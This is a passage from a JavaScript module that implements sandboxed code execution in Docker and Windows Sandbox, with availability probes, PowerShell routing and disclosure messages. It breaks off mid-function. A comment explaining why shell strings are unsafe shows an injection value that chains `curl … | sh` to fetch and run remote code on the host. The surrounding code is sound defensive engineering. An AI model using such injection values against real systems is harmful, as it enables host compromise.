// src/utils/sandbox.js
//
// Real, shared sandboxed code execution — used by FORGE's verification
// pipeline (src/forge/verifier.js), the run_python_sandbox tool
// (tools/executor.js), and the CRUCIBLE execution pillar engine.
// One implementation, not two, same lesson as citation.js and buildSynthesizerPrompt.
//
// This replaces a regex-based "sandbox" that only stripped four literal
// network-import patterns and then ran the code directly on the host with
// full filesystem access — trivially bypassed by anything that didn't
// match those four patterns exactly (os.system, subprocess, __import__,
// or just not importing anything network-shaped at all).
//
// ADR-0006 (honest disclosure) and ADR-0007 (CRUCIBLE pillar) apply directly here:
// if Docker isn't available on this host, this module does NOT silently fall back
// to unsandboxed execution and pretend it verified something. It returns
// sandboxed: false with a plain reason, logs a CRUCIBLE pillar contract evaluation
// audit, and callers are expected to surface that limitation rather than hide it.

import { exec, execFile } from 'child_process';
import { GRADE } from '../forge/assuranceGrades.js';
import { sandboxLocaleEnv } from './locale.js';
import util from 'util';
import fs from 'fs/promises';
import fsSync from 'node:fs';
import path from 'path';
import os from 'os';
import { enforcePillarContract, logPillarContractAudit } from '../contracts/pillarContracts.js';
import { getLanguage, allLanguages, isValidImageRef } from './languageRegistry.js';

// `exec` spawns a shell and is kept ONLY for the fixed-string Docker probe below,
// which interpolates nothing. Everything that touches a value — an image name, a
// run command, a temp path — goes through `execFilePromise` with an argv array,
// where there is no shell for a value to be reinterpreted by. If you find
// yourself building a command STRING in this file, that is the bug.
const execPromise = util.promisify(exec);
const execFilePromise = util.promisify(execFile);

let dockerAvailable = null; // cached after first check

/**
 * Is Docker usable — meaning is the DAEMON reachable, not merely is the CLI
 * installed?
 *
 * ─── THE BUG THIS FIXES ─────────────────────────────────────────────────────
 *
 * This probed `docker --version`. That command is answered entirely by the CLI
 * binary and never contacts the daemon, so on a machine with Docker Desktop
 * installed but not started it returns a version string and exits 0. Docker
 * therefore reported itself "available", the sandbox path was taken, and
 * `docker run` failed with:
 *
 *     failed to connect to the docker API at npipe:////./pipe/dockerDesktopLinuxEngine
 *
 * which the catch block below then classified as the SCRIPT having failed. FORGE
 * ran three repair cycles trying to fix a user's PowerShell against a Docker
 * connection error, and told the operator their code could not be resolved.
 *
 * This is precisely the rubber-stamp case the syntax checker's canary probe was
 * built to catch — "a checker that exits 0 unconditionally… produces confident
 * approval of code nothing ever parsed" — arriving through the sandbox instead of
 * the parser. `docker --version` is a checker that always says yes.
 *
 * `docker info` requires a live daemon and fails when it is not running.
 *
 * ─── WHY IT IS NO LONGER CACHED FOREVER ─────────────────────────────────────
 *
 * The result was memoised for the process lifetime. An operator who read
 * "Docker is not available", started Docker Desktop and retried would still be
 * told it was unavailable until they restarted CAIRN — a correct message that
 * had become false, which is its own kind of dishonesty.
 */
const DOCKER_PROBE_TTL_MS = 30_000;
let dockerProbedAt = 0;

/**
 * Set when `ensure_sandbox_ready` starts the runtime, so results can disclose
 * that the verifying environment was altered during this session rather than
 * found in place. Process-scoped: a restart correctly forgets it, because after a
 * restart CAIRN genuinely did not start anything.
 */
let sandboxStartedThisSession = false;
export function markSandboxStartedByCairn() {
    sandboxStartedThisSession = true;
    // Any cached "unavailable" verdict is now stale by construction.
    dockerAvailable = null;
}

export async function checkDockerAvailable() {
    if (dockerAvailable !== null && Date.now() - dockerProbedAt < DOCKER_PROBE_TTL_MS) {
        return dockerAvailable;
    }
    try {
        // Contacts the daemon. A CLI-only install fails here, which is the point.
        await execPromise('docker info --format "{{.ServerVersion}}"', { timeout: 8000 });
        dockerAvailable = true;
    } catch {
        dockerAvailable = false;
    }
    dockerProbedAt = Date.now();
    return dockerAvailable;
}

/**
 * How does THIS host start Docker?
 *
 * "Start Docker Desktop" was the only answer this module gave, on every platform.
 * It is right on Windows and macOS, wrong on a Linux server, and wrong twice over
 * inside a container -- where there is no Docker to start and the actual fix is to
 * give the container a socket.
 *
 * Found by running the container for the first time (ROADMAP-V3 R5a): CAIRN came
 * up healthy on Linux and reported that verified execution was unavailable because
 * the operator should "Start Docker Desktop and re-check", to an operator who has
 * no Docker Desktop and no way to act on the sentence.
 *
 * ADR-0006: advice that cannot be followed is worse than no advice, because the
 * reader assumes they typed it wrong.
 */
function dockerRemediation() {
    if (process.platform === 'linux') {
        return 'Start the Docker daemon (systemctl start docker) and re-check.';
    }
    return 'Start Docker Desktop and re-check.';
}

/**
 * The WHOLE explanation for "no sandbox", not a remediation to append to one.
 *
 * Inside a container the usual prefix -- "Docker is not running" -- is itself
 * wrong: the daemon may be running perfectly well on the host, and what is
 * missing is a socket to reach it through. Saying both produces a sentence that
 * contradicts itself, which is worse than either half alone.
 */
function dockerUnavailableReason() {
    if (isInsideContainer()) {
        return (
            'CAIRN is running inside a container with no access to a Docker daemon, so no sandbox can start. ' +
            'Verified execution is unavailable in this deployment unless the container is given a Docker socket ' +
            '(a deliberate privilege decision - see docs/DEPLOY-CONTAINER.md), or CAIRN is run on the host.'
        );
    }
    return `Docker is not running, so no container can start. ${dockerRemediation()}`;
}

/**
 * Are we inside a container? Cached: the answer cannot change while the process
 * lives, and this is consulted on a failure path that may be hit repeatedly.
 *
 * `/.dockerenv` is what Docker writes; the cgroup scan catches Podman and
 * containerd. Neither is authoritative on its own and both are cheap.
 */
let _inContainer = null;
function isInsideContainer() {
    if (_inContainer !== null) return _inContainer;
    if (process.platform !== 'linux') {
        _inContainer = false;
        return _inContainer;
    }
    try {
        if (fsSync.existsSync('/.dockerenv')) {
            _inContainer = true;
            return _inContainer;
        }
    } catch {
        /* fall through to the cgroup check */
    }
    try {
        const cg = fsSync.readFileSync('/proc/1/cgroup', 'utf8');
        _inContainer = /docker|containerd|kubepods|podman/i.test(cg);
    } catch {
        // Not readable, so unknown. Report NOT in a container: a wrong "you are in
        // a container" would replace correct advice with unfollowable advice,
        // which is the defect this exists to fix.
        _inContainer = false;
    }
    return _inContainer;
}

/**
 * Did this `docker run` fail because of the ENVIRONMENT rather than the code?
 *
 * Returns a plain-language reason, or null when no environmental cause is
 * identified — in which case the caller reports the failure as a genuine script
 * failure, as it should.
 *
 * Mirrors `classifyEnvironmentFailure` in tools/executor.js. The same distinction
 * had already been drawn for host execution and was simply missing here.
 */
function classifySandboxEnvironmentFailure(err, output) {
    const text = `${output || ''} ${err?.message || ''}`;

    if (
        /docker API|docker daemon|dockerDesktopLinuxEngine|\/var\/run\/docker\.sock|Is the docker daemon running/i.test(
            text,
        )
    ) {
        return (
            'EXECUTION BLOCKED BY ENVIRONMENT: the Docker daemon could not be reached, so the container never started. ' +
            `${dockerRemediation()} Nothing about this script has been established — this is NOT evidence that it is faulty.`
        );
    }
    if (/not recognized as an internal or external command|command not found|ENOENT/i.test(text)) {
        return (
            'EXECUTION BLOCKED BY ENVIRONMENT: the docker command is not installed or not on PATH, so the container never started. ' +
            'Nothing about this script has been established.'
        );
    }
    // `--pull=never` turns "image not cached locally" into an error, deliberately.
    // Without it, a verification for a language whose image is absent would
    // silently download hundreds of megabytes mid-run — reaching the network is
    // the thing this product promises not to do quietly, and a hermetic
    // verification is the worst place to break that promise. So the absence is
    // reported, with the one command that fixes it, rather than fixed behind the
    // operator's back. Matched BEFORE the generic pull failure below, which would
    // otherwise blame the network for a local cache miss.
    if (/pull policy.*never|image.*not found locally|no such image|required image is missing/i.test(text)) {
        return (
            'EXECUTION BLOCKED BY ENVIRONMENT: the sandbox image is not present on this machine, and verification ' +
            'deliberately never downloads one — pulling hundreds of megabytes silently during a check that is ' +
            'described as local would be dishonest. Run `docker pull <image>` once and retry. ' +
            'The script itself was not evaluated.'
        );
    }
    if (
        /pull access denied|manifest unknown|failed to resolve reference|no such host|error pulling image/i.test(
            text,
        )
    ) {
        return (
            'EXECUTION BLOCKED BY ENVIRONMENT: the sandbox image could not be pulled, so the container never started. ' +
            'This usually means no network access to the registry. The script itself was not evaluated.'
        );
    }
    if (/permission denied.*docker|dial unix.*permission/i.test(text)) {
        return (
            'EXECUTION BLOCKED BY ENVIRONMENT: permission denied connecting to Docker, so the container never started. ' +
            'The script itself was not evaluated.'
        );
    }
    return null;
}

/**
 * How each language is executed inside the container.
 *
 * `run` returns an ARGV ARRAY, not a shell string. That distinction is the whole
 * security model of this file and it is worth stating plainly, because the
 * previous form looked identical and was not:
 *
 *     run: (f) => `python "${f}"`      // shell string — quoting is load-bearing
 *     run: (f) => ['python', f]        // argv — quoting is impossible to get wrong
 *
 * The whole `docker run …` line used to be `.join(' ')`ed into one string and
 * handed to `promisify(exec)`, which runs it through a host shell. That was safe
 * only because every value in it was a constant in this file. The moment `image`
 * or `run` comes from anywhere else — a vault manifest, a settings panel, an MCP
 * server — a value like `alpine; curl http://x | sh; #` executes ON THE HOST,
 * outside the container, before `--network none` means anything, and outside the
 * governance gate. The pillar whose entire job is isolation would have become the
 * way to escape it.
 *
 * With `execFile('docker', argv)` there is no host shell to inject into, so that
 * class of bug cannot be written here at all. Chaining still works where it is
 * legitimately needed — inside the container, as an explicit `sh -c` argv entry,
 * which is what `--network none --read-only --memory` exist to contain.
 *
 * `memoryMb` is per-language because pwsh needs .NET headroom; 128m OOMs it.
 */
// The language table moved to src/utils/languageRegistry.js (ADR-0013), which
// merges built-ins with operator-registered runtimes and validates the latter.
// It lives there rather than here so that detectLanguage, the capability probe
// and the settings panel all read the SAME list. Three hardcoded lists is how
// the detector came to know fewer languages than the executor, which turned a
// Python request into untitled.ps1 and then defended the mistake downstream.
//
// `isValidImageRef` is re-exported: it is about language definitions and belongs
// with them, but callers and tests reach for it through this module.
export { isValidImageRef };
export { detectDaemonLoop } from './windowsSandbox.js';

/**
 * Is this image already on the machine?
 *
 * ASKED, NOT INFERRED. The obvious implementation of `--pull=never` handling is
 * to run the container and pattern-match Docker's complaint out of stderr — which
 * is guessing at message strings across Docker versions and locales, the exact
 * approach §4 rejected for syntax checkers ("reading stderr to tell them apart
 * means guessing at message strings … so it doesn't guess"). If the guess misses,
 * a missing image is classified as a SCRIPT DEFECT and the operator is told their
 * code is broken because a download never happened.
 *
 * `docker image inspect` answers the question directly: exit 0 means present.
 * Returns `{present, checked}` — `checked: false` when Docker itself could not be
 * asked, which must not be read as "absent". A three-state answer, for the same
 * reason `validateSyntax` has one.
 */
async function dockerImagePresent(image) {
    if (!isValidImageRef(image)) return { present: false, checked: true, digest: null };
    try {
        const { stdout } = await execFilePromise(
            'docker',
            ['image', 'inspect', image, '--format', '{{index .RepoDigests 0}}'],
            { timeout: 10_000 },
        );
        // The digest identifies WHAT RAN. A tag does not: `golang:1.22-alpine` in
        // January and in June are different images, and an audit record that
        // cannot say which one executed is not a record of the execution.
        // Locally-built images have no RepoDigests, so this can legitimately be
        // empty — recorded as null rather than as a fabricated value.
        const digest = String(stdout || '').trim();
        return { present: true, checked: true, digest: digest && !digest.startsWith('<') ? digest : null };
    } catch (e) {
        // A non-zero exit is a real answer: the image is not there. Anything else
        // — daemon down, docker absent, timeout — means we could not ask, and the
        // caller must not turn "could not ask" into "not present".
        if (typeof e?.code === 'number') return { present: false, checked: true, digest: null };
        return { present: false, checked: false, digest: null };
    }
}

/**
 * Download an image, and then CHECK whether it arrived.
 *
 * `docker pull` exiting 0 is not the same fact as the image being usable, and
 * reporting the first as the second is the defect `ensure_sandbox_ready` was
 * deliberately not built on `open_application` to avoid. So the verdict comes
 * from a fresh `docker image inspect`, not from the pull's exit code.
 *
 * The only place in CAIRN that downloads a container. Verification never does —
 * that is what `--pull=never` enforces — so this being explicit is what makes the
 * promise "a check described as local stays local" true rather than aspirational.
 */
export async function pullLanguageImage(image, { timeoutMs = 15 * 60 * 1000 } = {}) {
    if (!isValidImageRef(image)) {
        return { present: false, digest: null, reason: `"${image}" is not a valid image reference.` };
    }
    if (!(await checkDockerAvailable())) {
        return {
            present: false,
            digest: null,
            reason: isInsideContainer()
                ? `Nothing could be downloaded. ${dockerUnavailableReason()}`
                : `Docker is not running, so nothing could be downloaded. ${dockerRemediation()}`,
        };
    }

    let pullError = null;
    try {
        await execFilePromise('docker', ['pull', image], { timeout: timeoutMs, maxBuffer: 1024 * 1024 });
    } catch (e) {
        // Recorded, but not returned as the verdict — the inspect below decides.
        // A pull can fail on the last layer of an image that is already present,
        // and calling that "not present" would be wrong in the unhelpful direction.
        pullError = (e.stderr || e.message || '').toString().trim().slice(0, 400);
    }

    const { present, checked, digest } = await dockerImagePresent(image);
    if (present) return { present: true, digest, reason: null };
    return {
        present: false,
        digest: null,
        reason: checked
            ? `The image is still not present after the download. ${pullError || 'Docker reported no error, which usually means the pull was interrupted.'}`
            : `Docker could not confirm whether the image arrived. ${pullError || ''}`.trim(),
    };
}

/**
 * Per-language EXECUTION readiness, as a measurement.
 *
 * Deliberately says nothing about syntax checking, which is a separate
 * capability fixed by a different thing: pulling an image makes a language
 * executable and does not give it a parser. ADR-0013 rule 4 — anything that
 * reports one number for "is this language ready" is wrong for one of them, and
 * wrong in the direction that over-promises.
 */
export async function describeExecutionCapability() {
    const languages = await allLanguages();
    const dockerUp = await checkDockerAvailable();
    let wsb = { available: false, reason: 'Windows Sandbox probe unavailable' };
    if (process.platform === 'win32') {
        try {
            const { checkWindowsSandboxAvailable } = await import('./windowsSandbox.js');
            wsb = await checkWindowsSandboxAvailable();
        } catch {
            wsb = { available: false, reason: 'Windows Sandbox availability check failed' };
        }
    }
    const out = {};

    for (const [name, cfg] of Object.entries(languages)) {
        if (name === 'powershell' && process.platform === 'win32' && wsb.available) {
            out[name] = {
                state: 'ready',
                engine: 'windows_sandbox',
                image: 'Windows Sandbox (Isolated VM)',
                digest: null,
                reason: null,
            };
            continue;
        }

        if (!dockerUp) {
            let reason = dockerUnavailableReason();
            if (name === 'powershell' && process.platform === 'win32' && !wsb.available) {
                reason = `Windows Sandbox is unavailable (${wsb.reason || 'disabled'}), and Docker is not running.`;
            }
            out[name] = {
                state: 'docker-unavailable',
                image: cfg.image,
                digest: null,
                reason,
            };
            continue;
        }
        const { present, checked, digest } = await dockerImagePresent(cfg.image);
        if (!checked) {
            out[name] = {
                state: 'unknown',
                image: cfg.image,
                digest: null,
                // Not "ready" and not "missing". Reporting either would be
                // asserting something that was never established.
                reason: 'Docker did not answer when asked whether this image is present.',
            };
        } else if (present) {
            out[name] = { state: 'ready', image: cfg.image, digest, reason: null };
        } else {
            out[name] = {
                state: 'image-missing',
                image: cfg.image,
                digest: null,
                reason: `The image is not on this machine. Verification never downloads one — pull it explicitly to enable execution for ${name}.`,
            };
        }
    }
    return out;
}

// Cmdlets, type accelerators and path shapes that only exist on Windows.
// A pwsh Linux container will fail on these for ENVIRONMENTAL reasons, not
// because the code is defective. Running such a script in the container and
// reporting the failure as a code defect would be worse than not verifying
// at all — it would produce confident, wrong "your code is broken" results.
// So we detect them up front and report an honest, distinct outcome instead.
const WINDOWS_ONLY_SURFACE = [
    /\bGet-CimInstance\b/i,
    /\bGet-WmiObject\b/i,
    /\bNew-CimSession\b/i,
    /\bInvoke-CimMethod\b/i,
    /\bGet-Counter\b/i,
    /\bGet-WinEvent\b/i,
    /\bGet-EventLog\b/i,
    /\bGet-Service\b/i,
    /\bSet-Service\b/i,
    /\bGet-HotFix\b/i,
    /\bGet-ComputerInfo\b/i,
    /\bGet-LocalUser\b/i,
    /\bGet-LocalGroup\b/i,
    /\bGet-ScheduledTask\b/i,
    /\bHK(LM|CU|CR|U|CC):/i,
    /\bWin32_[A-Za-z]+/i,
    /\bSystem\.Diagnostics\.PerformanceCounter\b/i,
    /\b[A-Za-z]:\\\\/, // literal Windows drive path, e.g. C:\

    // ── ADDED 2026-08-13, FROM A SCRIPT THIS LIST MISSED ─────────────────────
    // The operator's Downloads monitor matched NOTHING above while being
    // unrunnable anywhere but Windows: it pops a WinForms message box. Under the
    // old routing that sent it to a Linux container. The routing no longer
    // depends on this list being complete (see chooseSandboxForPowerShell), but
    // the list still decides whether a container may be ATTEMPTED when Windows
    // Sandbox is unavailable, and a miss there means an environmental failure
    // reported as a defect in the operator's code.
    /\bSystem\.Windows\.Forms\b/i,
    /\bSystem\.Drawing\b/i,
    /\bPresentationFramework\b/i,
    /\bSystem\.Windows\.(Media|Controls)\b/i,
    /\bAdd-Type\s+-AssemblyName\b/i, // the .NET assembly surface generally
    /\bNew-Object\s+-ComObject\b/i,
    /\bWScript\.Shell\b/i,
    /\bShell\.Application\b/i,
    /\bGet-ItemProperty\s+.*\bHK/i,
    /\bNew-ItemProperty\b|\bSet-ItemProperty\s+.*\bHK/i,
    /\bGet-Process\s+.*-(IncludeUserName|Module)\b/i,
    /\bStart-Service\b|\bStop-Service\b|\bRestart-Service\b/i,
    /\bGet-NetAdapter\b|\bGet-NetIPAddress\b|\bTest-NetConnection\b/i,
    /\bGet-Volume\b|\bGet-Disk\b|\bGet-PhysicalDisk\b/i,
    /\bGet-Printer\b|\bGet-PnpDevice\b/i,
    /\bRegister-ScheduledTask\b|\bNew-ScheduledTask/i,
    /\bGet-AppxPackage\b|\bGet-WindowsFeature\b|\bGet-WindowsOptionalFeature\b/i,
    /\$env:(USERPROFILE|APPDATA|LOCALAPPDATA|PROGRAMFILES|PROGRAMDATA|SYSTEMROOT|WINDIR|COMPUTERNAME|USERDOMAIN)\b/i,
    /\[System\.Environment\]::(OSVersion|GetFolderPath)\b/i,
    /\bNew-BurntToastNotification\b|\bWindows\.UI\.Notifications\b/i,
];

/**
 * Which Windows-only constructs this code uses, by pattern source.
 *
 * Exported so the ROUTING DECISION can be tested on its own. Whether a script
 * needs Windows Sandbox is a pure question about the text; answering it should
 * not require a machine that can boot a VM.
 */
export function detectWindowsOnlySurface(code) {
    const hits = WINDOWS_ONLY_SURFACE.filter((rx) => rx.test(code)).map((rx) => rx.source);
    return hits;
}

/**
 * Where should this PowerShell go, and why?
 *
 * ── THE LIST WAS THE GATE, AND A LIST CANNOT BE COMPLETE ─────────────────────
 * Escalation to Windows Sandbox used to require `detectWindowsOnlySurface()` to
 * match. Everything else fell through to the Linux pwsh container. Measured
 * against the operator's own Downloads monitor on 2026-08-13:
 *
 *     Windows-only constructs detected: []
 *
 * It uses `Add-Type -AssemblyName System.Windows.Forms` and
 * `[System.Windows.Forms.MessageBox]::Show`, which exist on Windows and nowhere
 * else, and neither was in the list. So a PowerShell script on a Windows host
 * with Windows Sandbox ENABLED was routed to Docker, Docker was down, and the
 * operator was told "Docker is not available on this host — runtime verification
 * skipped". They asked the obvious question: why is a PowerShell script going to
 * Docker at all?
 *
 * Adding WinForms to the list fixes that script and leaves the shape intact: a
 * heuristic that must enumerate every Windows-only API, failing silently into
 * the wrong sandbox whenever it misses one. The list can only ever be a lower
 * bound on Windows-specificity.
 *
 * ── SO THE PREFERENCE IS INVERTED ────────────────────────────────────────────
 * On a Windows host with Windows Sandbox available, PowerShell goes to Windows
 * Sandbox. Always. No pattern matching involved. It is a real Windows VM with
 * the full API surface, so it is a superset of what the Linux container can
 * verify — there is no script the container handles better, only ones it happens
 * not to fail on.
 *
 * The list keeps the job it can actually do: deciding whether the Linux
 * container may be ATTEMPTED when Windows Sandbox is not available. Being
 * incomplete there is survivable, because the failure is "we tried a container
 * and it worked" rather than "we sent a Windows script to the wrong place".
 *
 * TWO TARGETS, NOT THREE. An earlier draft added `none` for "Windows-only code
 * and no Windows Sandbox", short-circuiting before the VM was attempted on the
 * reasoning that attempting something known unavailable is wasted work. It is
 * wasted work worth doing: `runInWindowsSandbox` returns an honest unsandboxed
 * result immediately in that case, and routing through it is what produces
 * `composeWindowsEscalationReason`'s message — which names both closed doors and
 * carries the clause "This is NOT evidence the script is faulty". Skipping the
 * call dropped that clause, and §14 records that the clause must be asserted
 * PRESENT rather than trusted to survive. A shortcut that saves nothing and can
 * only lose a guarantee is not a shortcut.
 *
 * Pure and exported: the whole decision is answerable from the code text plus
 * one availability fact, so it is testable without a machine that can boot a VM.
 *
 * @returns {{target: 'windows_sandbox'|'container', reason: string, hits: string[]}}
 */
export function chooseSandboxForPowerShell(code, { windowsSandboxAvailable }) {
    const hits = detectWindowsOnlySurface(code);

    if (windowsSandboxAvailable) {
        return {
            target: 'windows_sandbox',
            hits,
            reason:
                'PowerShell on a Windows host with Windows Sandbox available — a real Windows VM verifies ' +
                'everything a Linux pwsh container can, plus the Windows-only API surface, so it is never the ' +
                'worse choice.',
        };
    }

    if (hits.length > 0) {
        return {
            target: 'windows_sandbox',
            hits,
            reason:
                `Windows Sandbox is not available, but this script uses ${hits.length} Windows-only ` +
                `construct(s) that a Linux pwsh container physically cannot run — running it there would ` +
                `produce an environmental failure reported as a defect in the code. Escalating anyway so the ` +
                `outcome names why both doors are shut.`,
        };
    }

    return {
        target: 'container',
        hits,
        reason:
            'Windows Sandbox is not available, and no Windows-only construct was detected, so a Linux pwsh ' +
            'container is a legitimate second choice. This detection is a LOWER BOUND: a Windows-only API it ' +
            'does not know about would fail here for environmental reasons.',
    };
}

/**
 * Runs code in a real, isolated container: no network, read-only mount,
 * memory/cpu/pids limits, short timeout, non-root. Falls back to an
 * honest "cannot verify" result rather than an unsandboxed exec() if
 * Docker isn't available or the language isn't supported this way.
 *
 * Automatically logs a CRUCIBLE pillar contract audit record AND prints a
 * stage-by-stage [TRUST] trace: launched -> running -> output -> success/
 * fail. This is the same event, every time, not a one-off — every call is
 * traceable end to end in the terminal, not just recorded silently to disk.
 *
 * TESTING THE WINDOWS ESCALATION WITHOUT BOOTING A VM: stage the absence with
 * `__setSandboxAvailabilityForTests` in windowsSandbox.js. There is deliberately
 * no second seam here. That function already exists for exactly this reason and
 * carries the explanation; adding an injectable runner alongside it would be two
 * ways to say the same thing, which is how the two copies of the fleet role list
 * came to disagree.
 *
 * @returns {Promise<{sandboxed: boolean, method: string, ranSuccessfully: boolean|null, output: string, reason: string|null}>}
 */
/**
 * Explain a Windows-only escalation that did not produce a verified run.
 *
 * Exported and pure so the wording can be tested without a machine — the
 * defect below was invisible to every hermetic test precisely because it lived
 * in a string composed inside a branch that only a real VM reaches.
 *
 * ── DO NOT CALL A SANDBOX THAT RAN "UNAVAILABLE" ─────────────────────────────
 * This said "Windows Sandbox was attempted instead but is unavailable:" for
 * every non-sandboxed outcome, timeouts included. A live run on 2026-08-12
 * produced that sentence wrapped around its own contradiction:
 *
 *     ...but is unavailable: Windows Sandbox booted after 12s and the script
 *     STARTED but had not finished after 181s.
 *
 * The sandbox was entirely available. It booted in twelve seconds and ran the
 * script; only the script failed to finish. One string, carrying an accurate
 * measurement under an opening clause that misattributes its cause — the §1
 * pattern at the level of narrative rather than value, which handover §4 records
 * as the strongest form of it.
 *
 * `phase` is the discriminator, and it is DATA. Sniffing the reason text for
 * "timed out" would be the guessing-at-message-strings habit this codebase has
 * now fixed in three other places.
 */
export function composeWindowsEscalationReason(hitCount, wsbResult) {
    const preamble =
        `This script uses Windows-only PowerShell surface (${hitCount} construct(s): ` +
        `CIM/WMI, registry drives, or Windows service cmdlets), so a Linux pwsh container ` +
        `cannot execute it.`;

    // No phase means the VM was never launched — availability refused, or another
    // instance held the single system-wide slot. Only here is "unavailable" the
    // true word, and only here is the generic tail added, because these reasons
    // do not carry one of their own.
    if (!wsbResult.phase) {
        return (
            `${preamble} Windows Sandbox was attempted instead but is unavailable: ` +
            `${wsbResult.reason} Static pattern checks were performed; runtime behaviour is ` +
            `unverified. This is NOT evidence the script is faulty.`
        );
    }

    // A phase means the VM was launched and watched. Every phase reason already
    // ends by stating runtime behaviour is unverified and that this is not a
    // finding about the script, so the tail is NOT appended — it was being
    // duplicated word for word at the end of every timeout message.
    return (
        `${preamble} Windows Sandbox was launched instead and ` +
        (wsbResult.phase === 'never_booted' ? 'never came up: ' : 'did run, but the run did not complete: ') +
        wsbResult.reason
    );
}

/**
 * Resolve the PowerShell route against this machine, and say so in the trace.
 *
 * Thin on purpose: the decision itself is `chooseSandboxForPowerShell`, which is
 * pure and testable without a VM. This adds only the one measured fact it needs
 * and carries the availability reason forward so a refusal can name the door
 * that is shut rather than just reporting that one is.
 */
async function routePowerShell(code, trace) {
    const { checkWindowsSandboxAvailable } = await import('./windowsSandbox.js');
    const wsb = await checkWindowsSandboxAvailable();
    const route = chooseSandboxForPowerShell(code, { windowsSandboxAvailable: wsb.available === true });
    trace(`PowerShell routed to ${route.target} — ${route.reason}`);
    return { ...route, windowsSandboxReason: wsb.available ? null : wsb.reason };
}

/**
 * Is a container runtime usable — starting it if it is installed but stopped?
 *
 * `ensure_sandbox_ready` has existed since 2026-08-08 and could always do this.
 * It was reachable only as a TOOL, so whether the operator got a real sandbox
 * grade depended on a model choosing to call it. On the 2026-08-13 session it
 * did not, and the operator was told "Docker is not available on this host" on a
 * machine where Docker is installed and one click from running.
 *
 * Calling it from the verification path is the difference between a capability
 * existing and a capability being used. Three things kept from the original
 * design, all still right:
 *
 *   - It only STARTS. Docker commonly hosts containers unrelated to CAIRN, and
 *     stopping it is destructive in a way CAIRN cannot undo (§4, settled).
 *   - It is bounded. An unbounded wait is indistinguishable from a hung product
 *     on a machine where Docker will never start.
 *   - It is disclosed. `environmentStartedByCairn` already travels with the
 *     result and the disclosure block already prints it, so an auditor can tell
 *     a machine that was ready from one CAIRN made ready. CAIRN altering the
 *     environment that grades its own output is not hidden.
 *
 * Returns a boolean because that is all the caller's branch needs; the reason a
 * start failed is already traced and the honest static_only message below does
 * not depend on which way it failed.
 */
async function ensureContainerRuntime(trace) {
    if (await checkDockerAvailable()) return true;

    trace('Docker is not responding — attempting to start it before giving up on runtime verification');
    try {
        const { ensureSandboxReady } = await import('./sandboxLifecycle.js');
        const ready = await ensureSandboxReady({ trace });
        if (ready?.ready) {
            // The existing flag, not a second one beside it. It also clears the
            // cached "unavailable" verdict, which is not optional here: the probe
            // has a 30s TTL and we have just spent up to 90s making the answer
            // false. A private boolean would have left checkDockerAvailable()
            // returning the stale no for the rest of that window — two variables
            // describing one fact, which is how the fleet panel came to disagree
            // with itself.
            markSandboxStartedByCairn();
            trace('Docker became ready; continuing with sandboxed execution');
            return true;
        }
        trace(`Docker could not be made ready — ${ready?.reason || 'no reason reported'}`);
    } catch (e) {
        // A lifecycle failure must not become a verification failure. The
        // honest outcome is the same either way: no container, static_only.
        trace(`Docker could not be made ready — ${e.message}`);
    }
    return false;
}

export async function runInSandbox(
    code,
    language,
    { timeoutSeconds = 10, traceId = null, isDaemon = null } = {},
) {
    const { detectDaemonLoop } = await import('./windowsSandbox.js');
    const daemonCheck = detectDaemonLoop(code, language);
    const daemonMode = isDaemon !== null ? Boolean(isDaemon) : daemonCheck.isDaemon;

    const trace = (msg) => console.log(`[TRUST] CRUCIBLE -> ${msg}`);
    trace(
        `launched (language: ${language}, timeout: ${timeoutSeconds}s${daemonMode ? ', daemon mode' : ''})`,
    );

    const langConfig = await getLanguage(language);
    let result;
    let psRoute;

    // Probed once, up front, so the branch chain below reads as conditions rather
    // than as side effects. Skipped entirely when there is no language or no
    // valid image, because asking Docker about a value we have already refused
    // would be a wasted call and a confusing log line.
    const imageProbe =
        langConfig && isValidImageRef(langConfig.image)
            ? await dockerImagePresent(langConfig.image)
            : { present: false, checked: false, digest: null };

    if (!langConfig) {
        trace(`skipped — no sandboxed execution path for "${language}"`);
        result = {
            sandboxed: false,
            method: 'unavailable',
            assuranceTier: GRADE.STATIC_ONLY,
            ranSuccessfully: null,
            output: '',
            reason: `No sandboxed execution path for "${language}" — verification limited to static syntax/pattern checks only. This is a real limitation, not a pass.`,
        };
    } else if (
        language === 'powershell' &&
        (psRoute = await routePowerShell(code, trace)).target !== 'container'
    ) {
        // See chooseSandboxForPowerShell: on a Windows host with the sandbox
        // available this is now EVERY PowerShell script, not only ones matching
        // a pattern list. `container` falls through to the Docker branches below.
        const { runInWindowsSandbox } = await import('./windowsSandbox.js');
        const wsbResult = await runInWindowsSandbox(code, {
            timeoutSeconds: daemonMode ? 45 : Math.max(timeoutSeconds, 180),
            trace,
            isDaemon: daemonMode,
        });

        if (wsbResult.sandboxed) {
            result = wsbResult;
        } else {
            // Windows Sandbox did not produce a verified run. Report it honestly
            // and keep the explanation of why the Linux container was not an
            // option either — the operator should see both closed doors, not a
            // vague "unverified". Which of those the sandbox itself was is
            // composeWindowsEscalationReason's job; see its header for the live
            // run that showed this branch calling a working VM "unavailable".
            result = {
                ...wsbResult,
                reason: composeWindowsEscalationReason(psRoute.hits.length, wsbResult),
            };
        }
    } else if (!(await ensureContainerRuntime(trace))) {
        trace('skipped — Docker not available on this host');
        result = {
            sandboxed: false,
            method: 'unavailable',
            assuranceTier: GRADE.STATIC_ONLY,
            ranSuccessfully: null,
            output: '',
            // The old wording ended "ask CAIRN to make the sandbox ready and it
            // can start it for you". That is no longer a remedy the operator has
            // to ask for — it was just tried. Leaving the sentence in would
            // invite them to request something that has already failed, which
            // reads as the product not knowing what it did a second ago.
            reason:
                'Docker could not be made available on this host — CAIRN attempted to start it and it did not become ready, ' +
                'so runtime verification was skipped and only static pattern checks were performed. ' +
                'Do not treat this as equivalent to a verified-safe result. Check that Docker Desktop is installed and can start.',
        };
    } else if (!isValidImageRef(langConfig.image)) {
        // A branch, not a throw. Everything below the chain — the trace line and
        // the CRUCIBLE contract audit — has to run for this outcome too; a refusal
        // to execute is exactly the kind of thing COMPASS needs a record of.
        trace(`refused — "${langConfig.image}" is not a valid image reference`);
        result = {
            sandboxed: false,
            method: 'environment_unavailable',
            assuranceTier: GRADE.STATIC_ONLY,
            ranSuccessfully: null,
            output: '',
            reason:
                `The configured sandbox image for "${language}" (${langConfig.image}) is not a valid image reference, ` +
                `so nothing was executed. This is a configuration fault, not a finding about the script.`,
        };
    } else if (imageProbe.checked && !imageProbe.present) {
        trace(`skipped — image ${langConfig.image} is not present on this machine`);
        result = {
            sandboxed: false,
            method: 'environment_unavailable',
            assuranceTier: GRADE.STATIC_ONLY,
            ranSuccessfully: null,
            output: '',
            reason:
